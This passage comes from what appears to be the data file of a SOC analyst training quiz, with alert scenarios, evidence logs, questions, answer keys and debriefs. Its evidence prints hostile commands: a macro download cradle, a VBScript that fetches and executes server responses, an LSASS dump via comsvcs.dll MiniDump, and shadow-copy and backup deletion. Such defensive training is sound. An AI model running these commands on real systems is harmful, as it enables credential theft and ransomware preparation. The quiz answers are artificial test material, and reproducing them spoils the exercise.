        kind: "log",
        tool: "entra-signin-errors",
        content: String.raw`TimeGenerated         IPAddress      City / Country    ResultType  DeviceId                               IsCompliant  AuthenticationRequirement   MFA detail
2026-12-15T10:04:13Z  192.0.2.10     London, GB        0           5c1e9a7b-2d44-4f0e-9b61-0c7e3f2aa931   true         multiFactorAuthentication   MFA completed (mobile app notification)
2026-12-15T10:22:40Z  203.0.113.50   Frankfurt, DE     0           5c1e9a7b-2d44-4f0e-9b61-0c7e3f2aa931   true         multiFactorAuthentication   MFA requirement satisfied by claim in the token`,
      },
      {
        label: "Network team IP register (extract)",
        kind: "text",
        content: String.raw`Range              Use                                         Notes
192.0.2.0/27       London office internet egress
203.0.113.48/29    Corporate VPN egress (Frankfurt point of presence)   All remote and office VPN traffic since the 2026-11-30 migration`,
      },
      {
        label: "VPN gateway log",
        kind: "log",
        content: String.raw`2026-12-15T10:21:58Z vpn-gw-fra01 event=session-start user=ines.carvalho client_ip=192.0.2.10 assigned_ip=10.99.4.23 egress=203.0.113.50 mfa=ok`,
      },
    ],
    questions: [
      verdictQuestion("fp", "The 'travel' is the company's own VPN egress in Frankfurt. The same compliant device signed in through the corporate VPN 42 seconds after the VPN session started, so the suspicious thing (a sign-in from somewhere else) did not happen. Some teams file this as benign positive; either way it is closed with no action on the account."),
      {
        id: "proof",
        type: "multi",
        prompt: "Which evidence proves the second sign-in was Ines herself? (Select all that apply.)",
        options: opts(
          "203.0.113.50 is inside the corporate VPN egress range 203.0.113.48/29",
          "The VPN gateway shows her session starting from the office IP 42 seconds before the sign-in, with egress 203.0.113.50",
          "Both sign-ins come from the same compliant device ID",
          "Both sign-ins succeeded",
        ),
        answer: ["a", "b", "c"],
        explanation: "Ownership of the IP, the VPN session record and the same managed device tie both sign-ins to one person. A successful sign-in proves nothing on its own: attackers with a stolen password and token succeed too.",
      },
      {
        id: "next",
        type: "single",
        prompt: "What should you do?",
        options: opts(
          "Close it with the evidence, and ask for the VPN egress range to be added as a known corporate location so the detection stops treating it as travel",
          "Reset her password just in case",
          "Escalate to incident response",
          "Disable her VPN access",
        ),
        answer: ["a"],
        explanation: "No action on the user is needed. The useful work is tuning: the VPN migration made every VPN user look like they jump to Frankfurt, so this will keep firing until the range is known to the detection.",
      },
      {
        id: "real",
        type: "single",
        prompt: "Which change to the evidence would have made this a likely true positive?",
        options: opts(
          "The second sign-in from an IP outside company ranges, on an unknown non-compliant device, with an MFA prompt the user did not start",
          "The second sign-in ten minutes later instead of eighteen",
          "The first sign-in from home instead of the office",
          "Both sign-ins using the same browser",
        ),
        answer: ["a"],
        explanation: "A foreign IP you do not own, a device you do not manage and an MFA prompt the user did not expect are the signals of a real takeover. The time gap or the user's starting point do not change much on their own.",
      },
    ],
    tools: ["entra-signin-errors", "subnet-calculator", "triage-playbooks", "incident-note-builder"],
    attack: ["T1078.004"],
    debrief: {
      summary: "Ines signed in from the London office, then connected to the corporate VPN, whose egress is in Frankfurt. The impossible-travel detection saw two countries in eighteen minutes, but both sign-ins were hers on the same managed device.",
      evidence: [
        "203.0.113.50 falls inside 203.0.113.48/29, the VPN egress range.",
        "VPN gateway session from her office IP with that egress, seconds before the second sign-in.",
        "Same DeviceId, compliant, MFA claim carried over from the first sign-in.",
      ],
      containment: [
        "No containment needed. Close as false positive with the three pieces of evidence in the note.",
        "Raise a tuning request: add the VPN egress range as a known corporate location in the detection.",
      ],
    },
  },
  {
    id: "id-oauth-consent",
    title: "'PDF Sign Helper' asks for mail and files access",
    category: "identity",
    difficulty: 3,
    minutes: 5,
    verdict: "tp",
    alert: {
      rule: "User consented to an app from an unverified publisher with high-privilege permissions",
      severity: "medium",
      host: "Cloud identity provider",
      user: "tom.blackwood@harbourline.example",
      time: "2026-12-10 16:07 UTC",
      source: "Cloud app governance",
    },
    brief: "No password was stolen and no malware ran. A user clicked 'Accept' on a permissions prompt. Work out what the app can do and how to remove it.",
    evidence: [
      {
        label: "Audit log: consent",
        kind: "log",
        content: String.raw`ActivityDisplayName           : Consent to application
Result                        : success
InitiatedBy                   : tom.blackwood@harbourline.example (192.0.2.44)
Target                        : PDF Sign Helper  (AppId 3f8e2c14-7b1d-4c52-9a8e-61d0c2f5b7a9)
ConsentContext.IsAdminConsent : False
ConsentAction.Permissions     : User.Read Mail.Read Mail.Send Files.ReadWrite.All offline_access
Publisher verified            : No
App home tenant               : external (multi-tenant app)
Reply URL                     : https://pdfsign-helper.example/oauth/callback`,
      },
      {
        label: "The email that started it",
        kind: "email",
        content: String.raw`From:    "Contracts Desk" <contracts@legal-docsign.example>
Subject: Signature needed: Harbourline service agreement 2027
Body:    Please review and sign the attached agreement.  [ Review & sign ] -> https://pdfsign-helper.example/start?doc=HL-2027-SA

Note from the user: the link took me to our normal company sign-in page, then a box asked me to give
"PDF Sign Helper" access. I clicked Accept so I could open the contract.`,
      },
      {
        label: "Activity by the app afterwards",
        kind: "log",
        content: String.raw`TimeGenerated (UTC)    Workload    Operation          AppId                                  ClientIP        Count
2026-12-10 16:09-17:30 Exchange    MailItemsAccessed  3f8e2c14-7b1d-4c52-9a8e-61d0c2f5b7a9   198.51.100.73   1,840 items
2026-12-10 16:15-16:52 OneDrive    FileDownloaded     3f8e2c14-7b1d-4c52-9a8e-61d0c2f5b7a9   198.51.100.73   212 files
2026-12-10 17:02       Exchange    Send               3f8e2c14-7b1d-4c52-9a8e-61d0c2f5b7a9   198.51.100.73   38 messages (same lure, internal recipients)`,
      },
    ],
    questions: [
      verdictQuestion("tp", "A phishing lure led the user to grant an unverified external app broad delegated access, and the app immediately pulled mail and files and sent the lure onward. That is an illicit consent grant."),
      {
        id: "attack",
        type: "single",
        prompt: "Which ATT&CK technique best describes getting the user to grant the app access?",
        options: opts("T1528 Steal Application Access Token", "T1110.003 Password Spraying", "T1621 Multi-Factor Authentication Request Generation", "T1539 Steal Web Session Cookie"),
        answer: ["a"],
        explanation: "ATT&CK places malicious OAuth app consent under T1528: the attacker obtains tokens that let their app act as the user. Using those tokens afterwards is T1550.001. No password or cookie was stolen here.",
      },
      {
        id: "offline",
        type: "single",
        prompt: "Which permission lets the app keep accessing data after Tom closes the browser, without him signing in again?",
        options: opts("offline_access", "User.Read", "Mail.Send", "Files.ReadWrite.All"),
        answer: ["a"],
        explanation: "offline_access lets the app receive a refresh token, which it can use to get new access tokens for as long as the grant and token stay valid. The others define what the app can reach, not how long.",
      },
      {
        id: "reset",
        type: "single",
        prompt: "Why is a password reset alone not enough here?",
        options: opts(
          "The consent grant stays in place after a password reset; the app's permission has to be removed separately",
          "Password resets do not apply to cloud accounts",
          "The attacker knows the new password",
          "Resetting the password deletes the evidence",
        ),
        answer: ["a"],
        explanation: "The attacker never had the password. Their access is the delegated permission grant to their app. Remove the grant (or the app's service principal in your tenant) and revoke the user's refresh tokens.",
      },
      {
        id: "next",
        type: "multi",
        prompt: "Which steps belong in the response? (Select all that apply.)",
        options: opts(
          "Revoke the app's consent and remove its service principal from the tenant",
          "Revoke Tom's sessions so refresh tokens issued for him stop working",
          "Work out which mail and files were accessed, and who received the 38 internal messages",
          "Restrict user consent to verified publishers or low-risk permissions, with an admin consent workflow",
          "Re-image Tom's laptop",
        ),
        answer: ["a", "b", "c", "d"],
        explanation: "Remove the grant, kill the tokens, scope the data exposure and stop the next user doing the same. Nothing ran on the laptop, so re-imaging it does not help.",
      },
    ],
    tools: ["jwt-decoder", "triage-playbooks", "hunt-query-generator", "ioc-extractor", "incident-note-builder"],
    attack: ["T1566.002", "T1528", "T1550.001", "T1114.002"],
    debrief: {
      summary: "A contract-signing lure sent Tom through the real sign-in page to a consent prompt for 'PDF Sign Helper', a multi-tenant app from an unverified publisher. He granted Mail.Read, Mail.Send, Files.ReadWrite.All and offline_access. The app read 1,840 mail items, downloaded 212 files and sent the lure to 38 colleagues.",
      evidence: [
        "Consent to application: user consent, unverified publisher, high-risk scopes.",
        "offline_access = long-lived refresh tokens for the app.",
        "MailItemsAccessed, FileDownloaded and Send by the app's AppId from an external IP.",
      ],
      containment: [
        "Revoke the delegated grant and delete the app's service principal; block the AppId.",
        "Revoke Tom's sessions; check the 38 recipients for further consents.",
        "Scope the data that left (mail and files) for legal and privacy review.",
        "Limit user consent; use the admin consent workflow for anything else.",
      ],
    },
  },

  // ---------------------------------------------------------------- ENDPOINT
  {
    id: "ep-office-macro",
    title: "Word spawns hidden PowerShell",
    category: "endpoint",
    difficulty: 1,
    minutes: 4,
    verdict: "tp",
    alert: {
      rule: "Office application spawned PowerShell with an encoded command",
      severity: "high",
      host: "HL-WS-0388 (10.20.3.88)",
      user: "HARBOURLINE\\r.adeyemi",
      time: "2026-12-02 11:16 UTC",
      source: "EDR",
    },
    brief: "A user opened an invoice from email. EDR caught Word starting PowerShell. Decode the command and decide what to block.",
    evidence: [
      {
        label: "Process tree",
        kind: "process",
        content: String.raw`11:16:40  OUTLOOK.EXE (PID 6012)
           └─ WINWORD.EXE (PID 7348)  "C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE" /n "C:\Users\radeyemi\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\8KQ2ZP1T\Invoice_DEC-2291.docm"
11:16:44              └─ powershell.exe (PID 8120)  [command line below]
11:16:45                  ├─ NetworkConnect  198.51.100.44:80  cdn-docsync.example   GET /a.ps1   200   9,214 bytes
11:16:47                  ├─ FileCreated     C:\Users\radeyemi\AppData\Local\Temp\wupd.exe
11:16:48                  └─ wupd.exe (PID 8444)  unsigned, first seen in the organisation today`,
      },
      {
        label: "PowerShell command line",
        kind: "process",
        tool: "powershell-decoder",
        content: `powershell.exe -nop -w hidden -enc ${MACRO_CRADLE}`,
      },
      {
        label: "Macro (extracted from the .docm)",
        kind: "text",
        content: String.raw`Sub AutoOpen()
    Dim s As String
    s = "powershell.exe -nop -w hidden -enc " & k1 & k2
    CreateObject("WScript.Shell").Run s, 0
End Sub`,
      },
    ],
    questions: [
      verdictQuestion("tp", "A macro in an emailed document launched hidden PowerShell, which downloaded and ran a script and then an unsigned executable. This is malware execution."),
      {
        id: "decode",
        type: "single",
        prompt: "Decode the -enc value (UTF-16LE base64). What does it do?",
        options: opts(
          "Downloads a script from cdn-docsync.example and runs it in memory",
          "Turns off Windows Defender",
          "Creates a scheduled task",
          "Uploads the user's documents to cdn-docsync.example",
        ),
        answer: ["a"],
        explanation: "It decodes to IEX (New-Object Net.WebClient).DownloadString('http://cdn-docsync.example/a.ps1'): fetch a script as text and run it with Invoke-Expression, a classic download cradle.",
      },
      {
        id: "techniques",
        type: "multi",
        prompt: "Which ATT&CK techniques are shown in the evidence? (Select all that apply.)",
        options: opts("T1204.002 Malicious File", "T1059.005 Visual Basic", "T1059.001 PowerShell", "T1218.011 Rundll32", "T1547.001 Registry Run Keys / Startup Folder"),
        answer: ["a", "b", "c"],
        explanation: "The user opened the file (T1204.002), the VBA macro ran (T1059.005) and started PowerShell (T1059.001). Nothing used rundll32, and no Run key appears in the evidence.",
      },
      {
        id: "block",
        type: "single",
        prompt: "Which indicator should you block first across the organisation?",
        options: opts(
          "cdn-docsync.example (and 198.51.100.44): every other copy of the document needs it to fetch the next stage",
          "10.20.3.88, the workstation's IP",
          "powershell.exe",
          "The sender's display name",
        ),
        answer: ["a"],
        explanation: "Blocking the download server breaks the chain for anyone else who opens the same document. Also add the .docm and wupd.exe hashes. Blocking an internal IP or powershell.exe is not practical, and display names are trivial to change.",
      },
      {
        id: "next",
        type: "single",
        prompt: "What is the right next step for the host?",
        options: opts(
          "Isolate it, collect wupd.exe and a.ps1, and purge Invoice_DEC-2291.docm from all mailboxes",
          "Kill powershell.exe and close the alert",
          "Run a full antivirus scan and close if clean",
          "Wait for the user to report problems",
        ),
        answer: ["a"],
        explanation: "An unsigned binary ran after a successful download, so assume the host is compromised. Contain it, keep the artefacts, and stop the same email reaching other users. An AV scan being clean is not proof: the binary is new to your environment.",
      },
    ],
    tools: ["powershell-decoder", "lolbin-explainer", "ioc-extractor", "file-inspector", "mitre-attack-lookup", "triage-playbooks"],
    attack: ["T1566.001", "T1204.002", "T1059.005", "T1059.001", "T1105"],
    debrief: {
      summary: "Invoice_DEC-2291.docm arrived by email. Its AutoOpen macro ran a hidden, encoded PowerShell download cradle that fetched a.ps1 from cdn-docsync.example, which in turn dropped and started wupd.exe.",
      evidence: [
        "WINWORD.EXE as parent of powershell.exe: Office should almost never start a shell.",
        "-nop -w hidden -enc: no profile, hidden window, encoded command.",
        "Decoded command: IEX + DownloadString from a .example domain.",
        "Unsigned, first-seen executable launched seconds later.",
      ],
      containment: [
        "Isolate HL-WS-0388; collect the docm, a.ps1 and wupd.exe.",
        "Block the domain and IP; add file hashes to the EDR block list.",
        "Purge the email and check who else opened it; hunt for WINWORD.EXE spawning shells.",
        "Enable the attack surface reduction rule that blocks Office apps from creating child processes, and block macros in files from the internet.",
      ],
    },
  },
  {
    id: "ep-lsass-comsvcs",
    title: "rundll32 and comsvcs.dll on a file server",
    category: "endpoint",
    difficulty: 2,
    minutes: 5,
    verdict: "tp",
    alert: {
      rule: "Possible LSASS memory dump via comsvcs.dll MiniDump",
      severity: "high",
      host: "HL-SRV-FILE02 (10.20.6.12)",
      user: "HARBOURLINE\\svc-backup",
      time: "2026-12-18 23:47 UTC",
      source: "EDR",
    },
    brief: "A service account ran rundll32 against comsvcs.dll late at night. Work out what was dumped, how the command arrived and where it came from.",
    evidence: [
      {
        label: "Security log 4624 just before",
        kind: "log",
        tool: "windows-event-lookup",
        content: String.raw`Event ID 4624  An account was successfully logged on.   2026-12-18 23:46:52 UTC   HL-SRV-FILE02
Logon Type:                 3
Account Name:               svc-backup
Account Domain:             HARBOURLINE
Workstation Name:           HL-WS-0612
Source Network Address:     10.20.6.31
Logon Process:              NtLmSsp
Authentication Package:     NTLM`,
      },
      {
        label: "Process tree",
        kind: "process",
        tool: "lolbin-explainer",
        content: String.raw`wmiprvse.exe (PID 3120)  C:\Windows\system32\wbem\wmiprvse.exe -secured -Embedding
 └─ cmd.exe (PID 5532)  cmd.exe /Q /c rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 668 C:\Windows\Temp\perf.bin full 1> \\127.0.0.1\ADMIN$\__1797637630.4417 2>&1
     └─ rundll32.exe (PID 5560)  rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 668 C:\Windows\Temp\perf.bin full`,
      },
      {
        label: "Running processes (extract)",
        kind: "text",
        content: String.raw`Image Name        PID   Session
lsass.exe          668   Services
svchost.exe        812   Services
wmiprvse.exe      3120   Services`,
      },
      {
        label: "File and share events after the dump",
        kind: "log",
        content: String.raw`23:47:14  Sysmon 11 FileCreate   Image=C:\Windows\System32\rundll32.exe  TargetFilename=C:\Windows\Temp\perf.bin  (48 MB)
23:49:30  Security 5145         Share Name=\\*\ADMIN$  Relative Target Name=Temp\perf.bin  Account=svc-backup  Source Address=10.20.6.31  Accesses=ReadData (or ListDirectory)`,
      },
    ],
    questions: [
      verdictQuestion("tp", "LSASS memory was dumped to disk by a remote command and then read back over the ADMIN$ share. That is credential theft."),
      {
        id: "pid",
        type: "single",
        prompt: "What is 668 in the MiniDump command?",
        options: opts("The process ID of lsass.exe", "The size of the dump in MB", "A port number", "The ID of the logon session"),
        answer: ["a"],
        explanation: "comsvcs.dll's MiniDump export takes a PID, an output path and 'full'. The process list shows lsass.exe is PID 668, so this writes a full memory dump of LSASS, which holds credential material for logged-on accounts.",
      },
      {
        id: "wmiexec",
        type: "single",
        prompt: "What does the parent chain plus \"1> \\\\127.0.0.1\\ADMIN$\\__<number> 2>&1\" suggest?",
        options: opts(
          "Remote command execution over WMI, writing output to the admin share so the operator can read it back (the pattern of wmiexec-style tools)",
          "A scheduled backup job writing its log",
          "Windows Update running a maintenance task",
          "A user typing the command in a local console",
        ),
        answer: ["a"],
        explanation: "wmiprvse.exe starting cmd.exe /Q /c with output redirected to \\\\127.0.0.1\\ADMIN$\\__<timestamp> is the well-known footprint of wmiexec-style remote execution. A local user would not have WMI as the parent.",
      },
      {
        id: "techniques",
        type: "multi",
        prompt: "Which ATT&CK techniques apply? (Select all that apply.)",
        options: opts("T1003.001 LSASS Memory", "T1047 Windows Management Instrumentation", "T1218.011 Rundll32", "T1558.003 Kerberoasting", "T1053.005 Scheduled Task"),
        answer: ["a", "b", "c"],
        explanation: "LSASS dumping (T1003.001), launched through WMI (T1047), using rundll32 to proxy the comsvcs.dll export (T1218.011). There is no Kerberos ticket request or scheduled task here.",
      },
      {
        id: "next",
        type: "multi",
        prompt: "Which response steps are right? (Select all that apply.)",
        options: opts(
          "Isolate HL-SRV-FILE02 and HL-WS-0612",
          "Reset svc-backup and every account that had a session on FILE02, starting with privileged ones",
          "Investigate HL-WS-0612 as the likely source of the attack",
          "Delete perf.bin and close the alert",
        ),
        answer: ["a", "b", "c"],
        explanation: "The dump was copied off at 23:49, so treat every credential in LSASS on FILE02 as stolen. The source workstation is where the attacker is operating from. Deleting the file does not undo the theft.",
      },
    ],
    tools: ["lolbin-explainer", "windows-event-lookup", "triage-playbooks", "timeline-builder", "hunt-query-generator"],
    attack: ["T1003.001", "T1047", "T1218.011", "T1078.002"],
    debrief: {
      summary: "From HL-WS-0612 (10.20.6.31), someone used svc-backup's credentials over NTLM to run commands on FILE02 through WMI. They dumped LSASS (PID 668) with comsvcs.dll MiniDump to C:\\Windows\\Temp\\perf.bin and read the 48 MB file back over ADMIN$ two minutes later.",
      evidence: [
        "4624 type 3 NTLM logon for svc-backup from 10.20.6.31 seconds before.",
        "wmiprvse.exe → cmd.exe /Q /c … 1> \\\\127.0.0.1\\ADMIN$\\__… (wmiexec-style).",
        "MiniDump 668 = lsass.exe PID; Sysmon 11 shows the dump file created.",
        "5145 ReadData on Temp\\perf.bin from the same source IP.",
      ],
      containment: [
        "Isolate both hosts; collect memory and the dump file evidence.",
        "Reset svc-backup and all accounts with sessions on FILE02; review where svc-backup is allowed to log on.",
        "Hunt for wmiprvse.exe → cmd.exe /Q /c and comsvcs MiniDump across servers.",
        "Turn on LSA protection (RunAsPPL) and Credential Guard where supported.",
      ],
    },
  },
  {
    id: "ep-scheduled-task",
    title: "A font installer leaves an hourly task behind",
    category: "endpoint",
    difficulty: 2,
    minutes: 4,
    verdict: "tp",
    alert: {
      rule: "Scheduled task created to run a script host from a user profile",
      severity: "medium",
      host: "HL-WS-0173 (10.20.1.73)",
      user: "HARBOURLINE\\j.kowalski",
      time: "2026-12-08 13:05 UTC",
      source: "Windows Security log (4698) via SIEM",
    },
    brief: "A designer downloaded a free font pack. A new scheduled task appeared a minute later. Read the task and decide.",
    evidence: [
      {
        label: "Event 4698: A scheduled task was created",
        kind: "log",
        tool: "windows-event-lookup",
        content: String.raw`Event ID 4698   2026-12-08 13:05:27 UTC   HL-WS-0173
Subject:
	Security ID:     HARBOURLINE\j.kowalski
	Account Name:    j.kowalski
	Account Domain:  HARBOURLINE
	Logon ID:        0x3A7F21
Task Information:
	Task Name:       \SyncHelperUpdate
	Task Content:
<Task version="1.2">
  <Triggers>
    <TimeTrigger>
      <Repetition><Interval>PT1H</Interval></Repetition>
      <StartBoundary>2026-12-08T13:05:00</StartBoundary>
      <Enabled>true</Enabled>
    </TimeTrigger>
  </Triggers>
  <Settings><Hidden>false</Hidden></Settings>
  <Actions Context="Author">
    <Exec>
      <Command>wscript.exe</Command>
      <Arguments>//B //E:vbscript C:\Users\j.kowalski\AppData\Roaming\SyncHelper\sync.dat</Arguments>
    </Exec>
  </Actions>
</Task>`,
      },
      {
        label: "Process tree",
        kind: "process",
        tool: "lolbin-explainer",
        content: String.raw`13:04:51  explorer.exe
            └─ FontPack_Setup.exe  C:\Users\j.kowalski\Downloads\FontPack_Setup.exe   (unsigned)
13:05:27        └─ schtasks.exe  schtasks /create /tn "SyncHelperUpdate" /tr "wscript.exe //B //E:vbscript C:\Users\j.kowalski\AppData\Roaming\SyncHelper\sync.dat" /sc hourly /f
14:05:00  svchost.exe (Schedule)
            └─ wscript.exe  wscript.exe //B //E:vbscript C:\Users\j.kowalski\AppData\Roaming\SyncHelper\sync.dat
                └─ NetworkConnect  203.0.113.90:443  cdn-syncfonts.example`,
      },
      {
        label: "sync.dat (excerpt)",
        kind: "text",
        content: String.raw`Set h = CreateObject("MSXML2.ServerXMLHTTP")
h.Open "GET", "https://cdn-syncfonts.example/c.php?id=" & CreateObject("WScript.Network").ComputerName, False
h.Send
If h.Status = 200 Then Execute h.responseText`,
      },
      {
        label: "Proxy: where the installer came from",
        kind: "log",
        content: String.raw`2026-12-08T13:04:02Z 10.20.1.73 j.kowalski GET https://free-fontpacks.example/FontPack_Setup.exe 200 application/octet-stream 2,481,152 referrer="https://search.example/ads?q=free+fonts"`,
      },
    ],
    questions: [
      verdictQuestion("tp", "An unsigned installer from an ad created a task that runs a script every hour, and that script downloads and executes whatever the server sends back. That is malware persistence with remote tasking."),
      {
        id: "attack",
        type: "single",
        prompt: "Which ATT&CK technique is the persistence?",
        options: opts("T1053.005 Scheduled Task", "T1547.001 Registry Run Keys / Startup Folder", "T1543.003 Windows Service", "T1546.003 Windows Management Instrumentation Event Subscription"),
        answer: ["a"],
        explanation: "schtasks /create and event 4698 show a scheduled task (T1053.005). No Run key, service or WMI subscription is involved.",
      },
      {
        id: "engine",
        type: "single",
        prompt: "What does //E:vbscript do in the task's arguments?",
        options: opts(
          "Tells wscript.exe to run the file as VBScript even though its extension is .dat",
          "Encrypts the script",
          "Runs the script with administrator rights",
          "Makes wscript.exe show an error box",
        ),
        answer: ["a"],
        explanation: "//E:engine picks the script engine, so a file with a harmless-looking extension still runs as VBScript. //B is batch mode, which suppresses prompts and errors. Neither changes privileges.",
      },
      {
        id: "hunt",
        type: "multi",
        prompt: "Which values are good for hunting on other hosts? (Select all that apply.)",
        options: opts(
          "The task name \\SyncHelperUpdate",
          "cdn-syncfonts.example and free-fontpacks.example",
          "The SHA-256 of FontPack_Setup.exe",
          "Logon ID 0x3A7F21",
          "wscript.exe on its own",
        ),
        answer: ["a", "b", "c"],
        explanation: "Task names, domains and the installer hash are specific to this campaign. A Logon ID only identifies one session on one host, and wscript.exe alone matches every legitimate script in the estate.",
      },
      {
        id: "next",
        type: "single",
        prompt: "What should you do with HL-WS-0173?",
        options: opts(
          "Isolate it, collect the installer and sync.dat, then remove the task and files and hunt for the same indicators elsewhere",
          "Delete the task and close the alert",
          "Disable the Task Scheduler service on all workstations",
          "Reset the user's password and close the alert",
        ),
        answer: ["a"],
        explanation: "The task already ran once and fetched code from the server, so you do not know what else happened. Contain, keep the artefacts, then clean up and scope. Disabling Task Scheduler breaks Windows.",
      },
    ],
    tools: ["lolbin-explainer", "windows-event-lookup", "file-inspector", "ioc-extractor", "hunt-query-generator", "triage-playbooks"],
    attack: ["T1204.002", "T1053.005", "T1059.005", "T1105"],
    debrief: {
      summary: "j.kowalski downloaded FontPack_Setup.exe from a search ad. The installer created an hourly task, \\SyncHelperUpdate, that runs sync.dat as VBScript; at 14:05 it ran and pulled commands from cdn-syncfonts.example.",
      evidence: [
        "4698 with a TimeTrigger repeating every hour and wscript.exe as the action.",
        "//E:vbscript to run a .dat file as script.",
        "sync.dat downloads a response and passes it to Execute (remote code).",
        "Process tree ties the task to the unsigned installer.",
      ],
      containment: [
        "Isolate the host; collect FontPack_Setup.exe, sync.dat and the task XML.",
        "Remove the task and files; block both domains.",
        "Hunt for the task name, domains and hash; review what the script fetched.",
        "Block unsigned executables from Downloads with application control where possible.",
      ],
    },
  },
  {
    id: "ep-ransomware-precursor",
    title: "Shadow copies deleted on the file server at 2 a.m.",
    category: "endpoint",
    difficulty: 2,
    minutes: 4,
    verdict: "tp",
    alert: {
      rule: "Shadow copies deleted with vssadmin",
      severity: "high",
      host: "HL-SRV-FS01 (10.20.6.10)",
      user: "HARBOURLINE\\adm-backup2",
      time: "2026-12-20 02:13 UTC (Sunday)",
      source: "EDR",
    },
    brief: "Recovery points are being destroyed on the main file server on a Sunday night. Time matters. Decide fast and pick the first move.",
    evidence: [
      {
        label: "Logons and services before the alert",
        kind: "log",
        tool: "windows-event-lookup",
        content: String.raw`02:10:55  Security 4624  Logon Type 3  Account=adm-backup2  Source Network Address=10.20.9.14  Authentication Package=NTLM
02:11:02  System 7045    Service Name=PSEXESVC  Service File Name=%SystemRoot%\PSEXESVC.exe  Start Type=demand start  Account=LocalSystem
02:11:20  Sysmon 11      Image=C:\Windows\PSEXESVC.exe  TargetFilename=C:\ProgramData\svchst.exe  (unsigned, 312 KB)`,
      },
      {
        label: "Process tree",
        kind: "process",
        tool: "lolbin-explainer",
        content: String.raw`02:12:58  PSEXESVC.exe
            └─ cmd.exe /c C:\ProgramData\r.bat
                ├─ vssadmin.exe delete shadows /all /quiet
                ├─ wmic.exe shadowcopy delete /nointeractive
                ├─ bcdedit.exe /set {default} recoveryenabled No
                ├─ bcdedit.exe /set {default} bootstatuspolicy ignoreallfailures
                ├─ wbadmin.exe delete catalog -quiet
                └─ net.exe stop MSSQLSERVER /y`,
      },
      {
        label: "Context",
        kind: "text",
        content: "adm-backup2 is a backup administration account. The backup team says nobody is working tonight and no change is booked. C:\\ProgramData\\svchst.exe has not run yet.",
      },
    ],
    questions: [
      verdictQuestion("tp", "An admin account logged on from a workstation over NTLM, PsExec dropped an unsigned file with a system-like name, and a batch file is wiping every recovery option. This is the step right before ransomware encryption."),
      {
        id: "attack",
        type: "single",
        prompt: "Which ATT&CK technique is vssadmin delete shadows?",
        options: opts("T1490 Inhibit System Recovery", "T1486 Data Encrypted for Impact", "T1485 Data Destruction", "T1070.001 Clear Windows Event Logs"),
        answer: ["a"],
        explanation: "Deleting shadow copies and backup catalogues removes the easy way back after encryption: T1490. Encryption itself (T1486) has not started yet.",
      },
      {
        id: "recovery",
        type: "multi",
        prompt: "Which other commands in r.bat also inhibit recovery? (Select all that apply.)",
        options: opts(
          "wmic.exe shadowcopy delete",
          "bcdedit /set {default} recoveryenabled No",
          "bcdedit /set {default} bootstatuspolicy ignoreallfailures",
          "wbadmin delete catalog -quiet",
          "net stop MSSQLSERVER /y",
        ),
        answer: ["a", "b", "c", "d"],
        explanation: "WMI shadow deletion, turning off Windows Recovery, ignoring boot failures and deleting the backup catalogue all remove recovery options (T1490). Stopping SQL Server is Service Stop (T1489): it frees database files so they can be encrypted.",
      },
      {
        id: "first",
        type: "single",
        prompt: "What is the first thing to do?",
        options: opts(
          "Isolate FS01 and the source 10.20.9.14 with EDR now, disable adm-backup2, and escalate as a major incident",
          "Restore the shadow copies",
          "Wait to see whether files get encrypted",
          "Reboot FS01 to stop the batch file",
        ),
        answer: ["a"],
        explanation: "Encryption often follows quickly once recovery has been wiped. Network isolation stops spread while keeping the machine and its memory available for investigation. The shadow copies are already gone, and a reboot throws away memory evidence while the attacker still holds the account and can come straight back.",
      },
    ],
    tools: ["lolbin-explainer", "windows-event-lookup", "triage-playbooks", "timeline-builder", "incident-note-builder"],
    attack: ["T1078.002", "T1569.002", "T1021.002", "T1490", "T1489", "T1036"],
    debrief: {
      summary: "At 02:10 an attacker used adm-backup2 from 10.20.9.14 to PsExec onto FS01, dropped C:\\ProgramData\\svchst.exe, and ran a batch file that deletes shadow copies and backup catalogues, disables Windows Recovery and stops SQL Server. These are the final preparation steps before ransomware encryption.",
      evidence: [
        "4624 type 3 + 7045 PSEXESVC seconds apart: remote service execution.",
        "Unsigned svchst.exe (one letter off svchost.exe) in ProgramData.",
        "vssadmin / wmic / bcdedit / wbadmin in one batch: recovery inhibition.",
        "No change booked; backup team not working.",
      ],
      containment: [
        "Isolate FS01 and 10.20.9.14; disable adm-backup2; declare a major incident.",
        "Block svchst.exe by hash estate-wide; hunt for PSEXESVC and r.bat on other servers.",
        "Protect backups: check offline/immutable copies are intact and disconnect backup consoles from the domain if needed.",
        "Find how the attacker got adm-backup2 and what else they touched.",
      ],
    },
  },
  {
    id: "ep-psexec-patching",
    title: "PsExec on six servers during a change window",
    category: "endpoint",
    difficulty: 2,
    minutes: 4,
    verdict: "btp",
    alert: {
      rule: "PsExec service installed on multiple hosts",
      severity: "medium",
      host: "HL-SRV-APP01 to HL-SRV-APP06",
      user: "HARBOURLINE\\adm-r.lindqvist",
      time: "2026-12-16 22:14 UTC (Wednesday)",
      source: "SIEM correlation on System 7045",
    },
    brief: "The same detection that fires before ransomware. This time it is a Wednesday evening and someone from IT is named. Check before you panic, and before you wave it through.",
    evidence: [
      {
        label: "System 7045 on HL-SRV-APP03 (same on all six)",
        kind: "log",
        tool: "windows-event-lookup",
        content: String.raw`Event ID 7045   A service was installed in the system.   2026-12-16 22:14:09 UTC
Service Name:        PSEXESVC
Service File Name:   %SystemRoot%\PSEXESVC.exe
Service Type:        user mode service
Service Start Type:  demand start
Service Account:     LocalSystem`,
      },
      {
        label: "Process on the jump host HL-ADM-JUMP01 (10.20.1.5)",
        kind: "process",
        tool: "lolbin-explainer",
        content: String.raw`22:14:02  User=HARBOURLINE\adm-r.lindqvist
PsExec64.exe \\HL-SRV-APP01,HL-SRV-APP02,HL-SRV-APP03,HL-SRV-APP04,HL-SRV-APP05,HL-SRV-APP06 -s msiexec.exe /i \\HL-SRV-FILE01\Patches\MonAgent-7.4.2.msi /qn /norestart
Signer: valid signature (Sysinternals tool)`,
      },
      {
        label: "Change record CHG-20431",
        kind: "text",
        content: String.raw`Title:        Upgrade monitoring agent to 7.4.2 on APP01-APP06
Implementer:  Rasmus Lindqvist (Server team)
Window:       2026-12-16 22:00-23:30 UTC
Method:       PsExec from HL-ADM-JUMP01 using personal admin account
Approved:     CAB, 2026-12-14`,
      },
      {
        label: "Logons",
        kind: "log",
